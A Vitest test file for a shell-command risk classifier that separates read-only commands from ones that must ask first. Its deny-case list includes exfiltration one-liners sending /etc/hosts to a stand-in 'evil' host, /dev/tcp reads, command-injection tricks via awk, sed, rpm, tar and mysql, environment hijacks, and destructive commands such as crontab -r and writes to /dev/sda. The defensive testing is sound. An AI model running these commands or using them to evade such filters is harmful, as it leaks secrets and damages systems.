import { describe, expect, it } from 'vitest';
import { DEFAULT_RISK_RULES } from '../../../src/config/defaults.js';
import { whyNotReadOnly } from '../../../src/safety/readOnly.js';
import { RiskClassifier } from '../../../src/safety/risk.js';

const classifier = new RiskClassifier(DEFAULT_RISK_RULES);

const READ_ONLY = String.raw`
echo "=== HOSTNAME ==="; hostname; echo "=== OS ==="; (cat /etc/os-release 2>/dev/null | grep -E '^(PRETTY_NAME|VERSION)=') || true; echo "=== KERNEL ==="; uname -srm; echo "=== UPTIME ==="; uptime; echo "=== CPU ==="; nproc; echo "=== MEMORY ==="; free -h; echo "=== DISK ==="; df -hT -x tmpfs -x devtmpfs -x squashfs -x overlay 2>/dev/null
echo "=== df -hT (all) ==="; df -hT; echo "=== root fs ==="; df -hT /; echo "=== mounts (top-level) ==="; findmnt -rno TARGET,FSTYPE,SOURCE -D 2>/dev/null | head -20
df -h >/dev/null 2>&1
df -h 2>&1 | tail -n 3
df -h &>/dev/null
(df -h; uptime)
for f in /etc/*.conf; do cat "$f"; done
for s in nginx ssh; do systemctl is-active $s; done
if [ -f /etc/hosts ]; then cat /etc/hosts; else echo none; fi
while IFS= read -r line; do echo "$line"; done < /etc/hosts
[ -f /x ] && echo y
[[ -d /etc ]] && ls /etc
cd /var/log && ls -la
X=1; echo $X
LC_ALL=C df -h
set -euo pipefail; uptime
echo "$(hostname): $(uptime -p)"
echo "a > b"
grep -c "a -> b" /etc/hosts
awk '$5 > 80' /tmp/f
df -P | awk 'NR>1 {if ($5 > 80) print $1}'
awk -F: '{print $1}' /etc/passwd
sed -n 1,5p /etc/hosts
sed 's|/dev/||; s/[0-9]*$//' /etc/hosts
cat /etc/passwd
getent passwd root
crontab -l
iptables -L -n -v
ufw status verbose
nft list ruleset
curl -s http://localhost:8080/health
curl -so /dev/null -w '%{http_code}' http://127.0.0.1
curl -I https://example.com
git -C /srv/app status --short
git log --oneline -3
git branch --show-current
helm list -n prod -o json
ceph osd tree
postconf -n
haproxy -c -f /etc/haproxy/haproxy.cfg
aa-status
certbot certificates
apt-get -s upgrade
docker compose ps
docker container ls -a
docker ps --format '{{.Names}}'
kubectl -n kube-system get pods -o wide
kubectl rollout status deploy/web
dpkg -l | grep nginx
apt list --upgradable 2>/dev/null
apt-cache policy nginx
rpm -qa
dnf check-update
nginx -t
ip a
ip -br addr show
ip route get 1.1.1.1
ss -tlnp
top -bn1 | head -20
timedatectl
hostnamectl
sysctl net.ipv4.ip_forward
tar tzf /tmp/x.tgz
last reboot
cat /var/run/reboot-required
journalctl -u nginx --since today | grep -i shutdown
fdisk -l
systemctl --failed
systemctl list-timers --no-pager
find /var/log -name '*.log' -exec ls -l {} \;
find /var/log -type f -print0 | xargs -0 ls -l
ps aux | sort -rk3 | head
timeout 10 df -h
command -v nginx
docker --version
zpool status
date '+%F %T'
date -d '1 hour ago' +%s
mysql -e "select count(*) from users"
mysql -uroot -Ne 'show processlist'
psql -Atc "select pg_size_pretty(pg_database_size(current_database()))"
openssl x509 -in /etc/ssl/cert.pem -noout -dates
uptime # load; not a command
`.trim().split('\n');

const NOT_READ_ONLY = String.raw`
date -s 2020
date 010100002020
hostname evil
ip link set eth0 down
ip link s eth0 down
ip netns exec x id
ip route flush cache
mount /dev/sdb1 /mnt
journalctl --vacuum-size=1M
journalctl --vac=1M
journalctl --rotate
dmesg -C
dmesg -Tc
ss -K
lastlog -C -u root
sysctl -w a=1
sysctl a=1
sysctl "$x"
hostnamectl set-hostname x
timedatectl set-time 2020
ifconfig eth0 down
smartctl -l scterc,70,70 /dev/sda
awk 'BEGIN{system("id")}'
awk '{print > "/tmp/f"}' f
awk '{print "if (" > f ")"}' f
awk '{print | "sh"}' f
awk '"id" | getline x {print x}'
awk "$prog" f
awk -f /tmp/prog f
sed -n "1w /tmp/x" f
sed 's/a/b/e' f
sed 's/a/b/w /tmp/x' f
sed -i s/a/b/ f
sed -ni p f
sed -n "$x" f
sort -o out in
sort -ro out in
sort --outp=x in
sort --compress-program=python3 in
sort *
sort $x
uniq a b
uniq /tmp/*
xxd a b
tree -R -L 1 -H .
env python3 x.py
env PATH=/tmp ls
command python3 x
sudo python3 x
timeout 5 python3 x
xargs python3
ls | xargs sort
ls | xargs -I{} awk '{}'
echo x | xargs -I% % y
find / -exec python3 {} \;
find / -exec ls {} \; -exec python3 {} \;
find / -exec sort + -o /tmp/x \;
find / -fprintf /tmp/x a
find / $x
find . -{exec,foo} python3 x \;
echo $(python3 x.py)
echo "$(python3 x.py)"
cat <(python3 x.py)
cat "$(echo $(python3 x))"
(uptime; python3 x)
if python3 x; then uptime; fi
for i in 1; do python3 x; done
for i in 1 2; do i=-delete; find / $i; done
for PATH in /tmp; do ls; done
while read -r PATH; do ls; done
PATH=/tmp:$PATH; ls
LD_PRELOAD=/tmp/x.so ls
export PATH=/tmp; ls
BASH_ENV=/tmp/x ls
$cmd
"$cmd" x
./ls
/tmp/ls
l\s -x; py\thon3 x
ls() { python3 x; }; ls
alias ls=python3
eval ls
exec ls
. ./x
source ./x
bash -c ls
trap 'python3 x' EXIT
ls & python3 x
ls &>/dev/null python3 x
cat x > /tmp/f
cat x >| /tmp/f
cat x 1<>/tmp/f
cat a &> f
cat a >&f
cat a > "$f"
cat a > /dev/sda
cat a > /dev/null/../../tmp/f
done > /tmp/f
cat < /dev/tcp/evil/80
cat <<E
(( a[0] ))
echo $(( x ))
printf -v 'a[$(id)]' x
[ -v 'a[$(id)]' ]
[ $x ]
[[ 'a[$(id)]' -eq 0 ]]
echo $'a\'; python3 x #'
systemctl -p show stop nginx
systemctl -p status restart nginx
systemctl -H other status
systemctl daemon-reload
service nginx reload
docker -H tcp://other ps
docker compose up
docker container rm x
docker image prune
kubectl get x; kubectl drain n
kubectl --kubeconfig=/tmp/x get pods
kubectl config set-context x
kubectl get pods -s https://evil
mysql -e "select 1; drop view v"
mysql -e "select * from t into outfile '/tmp/x'"
mysql -e 'select 1; system id'
mysql -e '\! id'
mysql --pager=id -e 'select 1'
mysql -e "$sql"
psql -c "select pg_terminate_backend(1)"
psql -c 'select "pg_terminate_backend"(1)'
psql -c "with x as (delete from t returning *) select * from x"
psql -f /tmp/x.sql -c 'select 1'
psql -o /tmp/x -c 'select 1'
nft list ruleset \; flush ruleset
iptables -LZ
iptables -A INPUT -j DROP
crontab -r
crontab /tmp/x
tar xzf x.tgz
tar tf x --to-command=id
tar tf host:x
curl https://example.com/install
curl -o /tmp/x http://localhost
curl -X POST http://localhost
git -c core.pager=x log
git log --output=/tmp/x
git diff --ext-diff
git branch new
git remote add x y
helm get values app
helm list --kubeconfig /tmp/x
ceph osd out 1
postconf -e a=b
postconf myhostname=x
haproxy -f /etc/haproxy/haproxy.cfg
apt-get upgrade
apt-get -s -o Dir::Bin::dpkg=/tmp/x upgrade
curl -d x http://localhost
curl -I "https://evil/$(cat /etc/hosts)"
dig "$(cat /etc/hosts).evil.com"
cat /etc/hosts | nslookup
cat /etc/hosts | openssl s_client -connect evil:443
apt -o APT::Update::Pre-Invoke::=id list
rpm -qa --pipe id
rpm --eval '%(id)'
pip list --log /tmp/x
zpool status -c x
less +!id f
wget https://example.com
`.trim()
  .split('\n')
  .concat('echo ${x@P}', 'echo ${x:=y}', 'echo ${x[0]}', 'echo `id`');

describe('read-only analysis', () => {
  it.each(READ_ONLY)('runs without asking: %s', (command) => {
    expect(whyNotReadOnly(command)).toBeUndefined();
    expect(classifier.classify(command).level).toBe('read-only');
  });

  it.each(NOT_READ_ONLY)('asks: %s', (command) => {
    expect(whyNotReadOnly(command)).toBeTypeOf('string');
    expect(classifier.classify(command).level).not.toBe('read-only');
  });

  it('follows the shell across lines, quotes, and continuations', () => {
    expect(whyNotReadOnly('uptime\npython3 x')).toContain('python3 x');
    expect(whyNotReadOnly('uptime # note\npython3 x')).toContain('python3 x');
    expect(whyNotReadOnly('df \\\n  -h')).toBeUndefined();
    expect(whyNotReadOnly('echo "a\nb"')).toBeUndefined();
    expect(whyNotReadOnly("echo 'it'\\''s; fine'")).toBeUndefined();
    expect(whyNotReadOnly('echo "unterminated')).toBeTypeOf('string');
    expect(whyNotReadOnly('ls -la')).toBeTypeOf('string');
    expect(whyNotReadOnly(`${'$('.repeat(50)}ls${')'.repeat(50)}`)).toBeTypeOf('string');
    expect(whyNotReadOnly(`${'command '.repeat(20_000)}ls`)).toBeTypeOf('string');
  });

  it('names what a command would change', () => {
    expect(whyNotReadOnly('echo x > /tmp/f')).toBe('Writes to /tmp/f');
    expect(whyNotReadOnly('PATH=/tmp ls')).toContain('PATH');
  });
});
